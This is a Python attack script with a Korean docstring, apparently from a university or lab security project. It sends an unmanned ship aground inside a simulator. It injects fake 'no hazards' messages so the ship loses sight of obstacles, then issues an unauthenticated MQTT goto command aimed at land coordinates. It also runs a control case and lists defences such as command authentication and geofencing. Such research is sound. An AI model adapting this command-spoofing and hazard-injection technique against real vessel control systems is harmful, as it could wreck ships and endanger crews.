"""
결합 공격 시나리오 — 통신 교란 + 좌초 유도 → 실제 좌초
=====================================================
PART B(통신 중계 · 찬민) + PART C(관제·명령 · 지현진) 합동 시나리오
MITRE ATT&CK for ICS : T0832/T0856(안전정보 교란) → T0831(Manipulation of Control)

[시나리오 논리]
  무인선박은 레이더(통신)로 암초·육지를 받아 자동 회피한다. 따라서 회피는 '통신에 의존'한다.
    1단계(통신 교란) : nav/hazards 에 가짜 '이상 없음'을 주입해 배를 장애물 블라인드로 만든다.
    2단계(좌초 유도) : 블라인드 상태의 배에 육지 좌표로 goto 를 준다.
    결과            : 배가 육지를 '못 보고' 회피 실패 → 실제 좌초(멈춤).

[핵심 발표 포인트]
  충돌 회피가 있어도, 그 회피가 통신에 의존하면 통신 교란으로 무력화된다.
  → '자율운항 안전기능 ≠ 명령 인가/통신 무결성'. 방어는 심층방어로 가야 한다:
     (a) 방송·명령 인증   (b) 지오펜스(육지 목적지 거부)
     (c) 통신에 의존하지 않는 온보드(로컬) 장애물 탐지

[대조 실험]
  --no-jam 으로 돌리면 교란 없이 같은 좌초 유도를 준다 →
  배가 육지를 레이더로 보고 해안 앞에서 저지(좌초 안 함). 전후 비교 지표.

※ 시뮬레이터 안에서만 동작. 기본 대상 ship_b (COLLISION=1 필요 — docker-compose 기본값).
  실행:  docker compose run --rm attacker python attacker/combo_jam_ground.py
         docker compose run --rm attacker python attacker/combo_jam_ground.py --no-jam
"""
import os
import json
import time
import math
import threading
import argparse
import urllib.request

import c_common as cc
from b_jam_hazards import jam

LAND_LAT, LAND_LON = 37.2450, 126.4850      # 영흥도 육지 좌표(좌초 목적지)


def get_land_polys():
    url = cc.ROC_BASE.rstrip("/") + "/api/obstacles"
    with urllib.request.urlopen(url, timeout=3) as r:
        d = json.loads(r.read().decode())
    return [g.get("poly", []) for g in d.get("land", [])]


def in_poly(lat, lon, poly):
    inside = False
    n = len(poly)
    j = n - 1
    for i in range(n):
        yi, xi = poly[i][0], poly[i][1]
        yj, xj = poly[j][0], poly[j][1]
        if ((yi > lat) != (yj > lat)) and (lon < (xj - xi) * (lat - yi) / (yj - yi) + xi):
            inside = not inside
        j = i
    return inside


def is_grounded(lat, lon, polys):
    return any(in_poly(lat, lon, p) for p in polys)


def run_once(ship="ship_b", lat=LAND_LAT, lon=LAND_LON, watch=70, jam_on=True):
    polys = get_land_polys()
    before = cc.snapshot(ship)
    if not before:
        print(f"[오류] {ship} 상태를 읽을 수 없음. 배가 켜져 있는지 확인:"
              f" docker compose up -d --build {ship}", flush=True)
        return {"error": "no ship"}
    d0 = cc.haversine_m(before["lat"], before["lon"], lat, lon)

    stop = threading.Event()
    jt = None
    if jam_on:
        jt = threading.Thread(target=jam, args=(watch + 10,), kwargs={"stop": stop}, daemon=True)
        jt.start()
        print("[1단계] 통신 교란 가동 — 배를 장애물 블라인드로 만드는 중(4초 대기)…", flush=True)
        time.sleep(4)
    else:
        print("[대조군] 통신 교란 없음 — 배는 레이더로 육지를 정상 인지함", flush=True)

    c = cc.mqtt_connect("attacker-c-combo")
    cc.publish_command(c, ship, {"cmd": "goto", "lat": lat, "lon": lon, "source": "ROC"})
    print(f"[2단계] 좌초 유도 — {ship} 에 육지 목적지 goto ({lat}, {lon}) 발행", flush=True)

    end = time.time() + watch
    t0 = time.time()
    min_land = d0
    grounded = False
    t_ground = None
    last_mode = None
    while time.time() < end:
        st = cc.snapshot(ship)
        if st:
            dl = cc.haversine_m(st["lat"], st["lon"], lat, lon)
            min_land = min(min_land, dl)
            if st.get("mode") != last_mode:
                print(f"    [{ship}] mode={st.get('mode')} 속력={st.get('speed')}kn "
                      f"pos=({st.get('lat')},{st.get('lon')}) 회피={st.get('avoiding')} "
                      f"암초감시={st.get('reef_watch')}", flush=True)
                last_mode = st.get("mode")
            if st.get("aground") or is_grounded(st["lat"], st["lon"], polys):
                grounded = True
                t_ground = round(time.time() - t0, 1)
                print(f"    ★★ 좌초 확인! pos=({st['lat']}, {st['lon']}) · t+{t_ground}s", flush=True)
                break
        time.sleep(1)

    c.loop_stop()
    c.disconnect()
    if jt:
        stop.set()
        time.sleep(0.3)

    verdict = "좌초 발생 (YES)" if grounded else "좌초 안 함 (NO · 해안 앞 저지)"
    print("", flush=True)
    print(f"[결과] 통신교란={'ON' if jam_on else 'OFF'} · {verdict} · "
          f"육지까지 최근접 {min_land:.0f} m"
          + (f" · 좌초까지 {t_ground}s" if grounded else ""), flush=True)
    if jam_on and grounded:
        print("       → 회피가 통신에 의존하므로, 통신 교란으로 무력화되어 좌초함.", flush=True)
    if not jam_on and not grounded:
        print("       → 교란이 없으면 배가 육지를 보고 회피해 좌초를 면함(대조군).", flush=True)
    return {"attack": "combo_jam_ground", "ship": ship, "jam": jam_on,
            "grounded": grounded, "min_dist_to_land_m": round(min_land, 1),
            "time_to_ground_s": t_ground}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="통신 교란 + 좌초 유도 결합 시나리오")
    ap.add_argument("--ship", default="ship_b")
    ap.add_argument("--lat", type=float, default=LAND_LAT)
    ap.add_argument("--lon", type=float, default=LAND_LON)
    ap.add_argument("--watch", type=int, default=70, help="관찰 시간(초)")
    ap.add_argument("--no-jam", action="store_true", help="통신 교란 없이(대조군) 좌초 유도만")
    a = ap.parse_args()
    run_once(a.ship, a.lat, a.lon, a.watch, jam_on=not a.no_jam)
